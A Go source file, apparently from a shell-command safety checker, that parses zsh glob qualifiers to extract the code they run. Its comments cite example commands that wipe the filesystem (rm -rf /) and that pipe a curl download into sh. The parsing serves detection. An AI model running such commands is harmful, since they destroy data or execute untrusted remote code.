package engine

import (
	"slices"
	"strings"
)

// zsh glob qualifiers. A group in parentheses at the end of a word that
// holds a pattern, *(.) or **/*(om[1]), lists qualifiers, and two of them run
// code for each file the pattern matches:
//
//	*(e:CODE:)  e takes a delimited string and evaluates it as shell code
//	*(+NAME)    + takes a name and runs it as a command
//
// Both also run under the sort qualifiers (oe:CODE:, O+NAME) and after ^
// and -. zsh reads the qualifier list after quote removal, so
// *(e:'rm -rf /':) runs `rm -rf /`. The code is a command of the text, as
// the body of $(...) is.

// zshQualGlued reports whether a "(" after c is glued to a word, where zsh
// reads it as a glob group or a qualifier list. A "(" after "=" opens an
// array, after "$" a substitution, after "<" or ">" a process substitution.
func zshQualGlued(c byte) bool {
	return strings.IndexByte(" \t\n;&|<>()=$`'\"", c) < 0
}

// zshQualifierCode returns the code that the qualifier list of the group
// s[i:end] runs, where s[i] is "(" and end is past its ")". The group must
// end its word, or start with "#q" (the extendedglob form, which may stand
// anywhere in a word).
func zshQualifierCode(s string, i, end int) []string {
	if end-1 <= i+1 || end > len(s) {
		return nil
	}
	raw := s[i+1 : end-1]
	inner := zshDequote(raw)
	if strings.HasPrefix(inner, "#q") {
		inner = inner[2:]
		raw = strings.TrimPrefix(raw, "#q")
	} else if end < len(s) && strings.IndexByte(" \t\n;&|<>)", s[end]) < 0 {
		return nil
	}
	// zsh 5.9 ends an argument at its delimiter even inside quotes, so
	// *(e:'curl http://x | sh':) fails to parse and runs nothing. The text
	// in the quotes is still read as code too: it is what the command
	// means to run, and the reading costs only a check of more text.
	code := zshParseQualifiers(inner, false)
	for _, c := range zshParseQualifiers(raw, true) {
		if !slices.Contains(code, c) {
			code = append(code, c)
		}
	}
	return code
}

// zshParseQualifiers reads a qualifier list and returns the code of its e
// and + qualifiers. It reads every flag zsh 5.9 documents; an unknown byte
// is passed over, so a list zsh rejects yields at most extra code to check.
// q is dequoted, or with quoted set it is raw text, where a delimiter
// inside quotes does not end an argument and each argument is dequoted.
func zshParseQualifiers(q string, quoted bool) []string {
	var code []string
	delimited := func(k int) (string, int) { return zshQualDelimited(q, k, quoted) }
	digits := func(k int) int {
		for k < len(q) && (q[k] == '+' || q[k] == '-') {
			k++
		}
		for k < len(q) && q[k] >= '0' && q[k] <= '9' {
			k++
		}
		return k
	}
	for k := 0; k < len(q); {
		switch c := q[k]; c {
		case ':':
			// Modifiers (:h, :s/a/b/) follow; they run no code.
			return code
		case 'e':
			body, next := delimited(k + 1)
			if next > k+1 {
				code = append(code, body)
			}
			k = next
		case '+':
			j := k + 1
			for j < len(q) && (isNameChar(q[j]) || q[j] == '-' || q[j] == '.' || q[j] == '/') {
				j++
			}
			if j > k+1 {
				code = append(code, q[k+1:j])
			} else if j < len(q) {
				// +{...} and other shapes zsh may read as code.
				body, next := delimited(j)
				code = append(code, body)
				j = next
			}
			k = j
		case 'u', 'g', 'P':
			if k+1 < len(q) && (q[k+1] >= '0' && q[k+1] <= '9') {
				k = digits(k + 1)
			} else {
				_, k = delimited(k + 1)
			}
		case 'f':
			j := k + 1
			if j < len(q) && strings.IndexByte("01234567ugoa=+-,rwxXst", q[j]) < 0 {
				_, k = delimited(j)
				continue
			}
			for j < len(q) && strings.IndexByte("01234567ugoa=+-,rwxXst", q[j]) >= 0 {
				j++
			}
			k = j
		case 'a', 'm', 'c':
			j := k + 1
			if j < len(q) && strings.IndexByte("Mwhms", q[j]) >= 0 {
				j++
			}
			k = digits(j)
		case 'L':
			j := k + 1
			if j < len(q) && strings.IndexByte("kKmMpP", q[j]) >= 0 {
				j++
			}
			k = digits(j)
		case 'l', 'd', 'Y':
			k = digits(k + 1)
		case '[':
			j := strings.IndexByte(q[k:], ']')
			if j < 0 {
				return code
			}
			k += j + 1
		default:
			// Flags with no argument (/ . @ = p * % r w x ... N D n M T ^ -
			// ,), and o and O, whose sort key is the next qualifier byte:
			// oe:CODE: and o+NAME run code.
			k++
		}
	}
	return code
}

// zshQualDelimited reads the delimited argument of a qualifier that starts
// at q[k]: the delimiter is q[k], and ( [ { < close with ) ] } >. It returns
// the argument and the index past the closing delimiter, or k when there is
// no argument. With quoted set, a delimiter inside quotes or after a
// backslash does not close, and the argument is dequoted.
func zshQualDelimited(q string, k int, quoted bool) (string, int) {
	if k >= len(q) {
		return "", k
	}
	open := q[k]
	close := open
	switch open {
	case '(':
		close = ')'
	case '[':
		close = ']'
	case '{':
		close = '}'
	case '<':
		close = '>'
	}
	if quoted {
		for j := k + 1; j < len(q); j++ {
			if next, ok := skipShellQuote(q, j); ok {
				j = next - 1
				continue
			}
			switch q[j] {
			case '\\':
				j++
			case '"':
				j = skipDoubleQuoteRaw(q, j) - 1
			case close:
				return zshDequote(q[k+1 : j]), j + 1
			}
		}
		return zshDequote(q[k+1:]), len(q)
	}
	j := strings.IndexByte(q[k+1:], close)
	if j < 0 {
		return q[k+1:], len(q)
	}
	return q[k+1 : k+1+j], k + 1 + j + 1
}

// zshDequote removes the quotes and backslashes of s the way the shell
// removes them before it reads a qualifier list. Expansions stay as they
// are written.
func zshDequote(s string) string {
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		if next, closed, ok := skipShellQuoteEnd(s, i); ok {
			switch {
			case s[i] == '$':
				b.WriteString(s[i:next])
			case closed:
				b.WriteString(s[i+1 : next-1])
			default:
				b.WriteString(s[i+1 : next])
			}
			i = next - 1
			continue
		}
		switch c := s[i]; c {
		case '\\':
			if i+1 < len(s) {
				i++
				b.WriteByte(s[i])
			}
		case '"':
			i++
			for i < len(s) && s[i] != '"' {
				if s[i] == '\\' && i+1 < len(s) && isDquoteEscape(s[i+1]) {
					i++
				}
				b.WriteByte(s[i])
				i++
			}
		default:
			b.WriteByte(c)
		}
	}
	return b.String()
}
